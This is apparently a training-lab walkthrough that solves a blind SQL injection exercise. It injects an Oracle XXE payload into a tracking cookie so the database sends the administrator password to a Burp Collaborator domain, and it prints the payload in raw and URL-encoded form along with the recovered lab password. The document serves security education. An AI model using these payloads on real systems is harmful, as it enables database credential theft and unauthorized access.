Lab: Blind SQL Injection with Out-of-Band Data Exfiltration

**Description:**
This lab contains an asynchronous blind SQL injection vulnerability in the tracking cookie used for analytics. Because queries execute on a separate thread, timing or conditional response logic cannot be used directly. Instead, we can trigger an out-of-band (OOB) XXE (XML External Entity) connection inside the SQL query, forcing the database to exfiltrate the administrator password to a controlled domain.

![Lab Instructions](images/lab-info-instructions.jpg)

**Tools Used:**
- **BurpSuite Professional** - For intercepting requests, utilizing Burp Collaborator to capture out-of-band interactions, and automating the payload.

---

### Step 1: Set Up Burp Collaborator

I generated an external domain using Burp Collaborator to receive the out-of-band database connections.

1. Opened the **Collaborator** tab inside Burp Suite Professional.
2. Clicked **"Copy to clipboard"** to acquire a unique Collaborator subdomain payload (e.g. `xyz.oastify.com`).

---

### Step 2: Craft Out-of-Band Payload

I constructed a payload combining SQL injection with XXE to trigger a DNS and HTTP lookup containing the administrator password in the requested subdomain.

* **Base Payload:**
  ```sql
  TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">%remote;]>'),'/l')+FROM+dual--
  ```

---

### Step 3: Insert Collaborator Payload

I intercepted a tracking request in Burp Suite and inserted my unique Collaborator subdomain into the XXE payload.

* **Modified Cookie Payload:**
  ```text
  TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--
  ```

![Repeater Query with Payload](images/repeater-query-out-of-band.jpg)

---

### Step 4: Monitor Collaborator Interactions

I sent the request and monitored the Burp Collaborator tab to capture incoming connection requests containing the password.

1. Sent the modified request via Burp Repeater.
2. Switched to the **Collaborator** tab and clicked **"Poll now"**.
3. Captured both DNS and HTTP requests containing the exfiltrated database data inside the host headers.

![Collaborator Interactions - DNS and HTTP Requests After Poll](images/collaborator-and-request-header-dom-pass.jpg)

* **Extracted Password:** `9ulb8sjvdcp07sjqyu89`

---

### Step 5: Authenticate as Administrator

I logged in using the extracted password.

* **Login Credentials:**
  * **Username:** administrator
  * **Password:** 9ulb8sjvdcp07sjqyu89

**Result:** Successfully authenticated as the administrator, solving the lab!

![Lab Solved - Administrator Login](images/lab-solved-flag.jpg)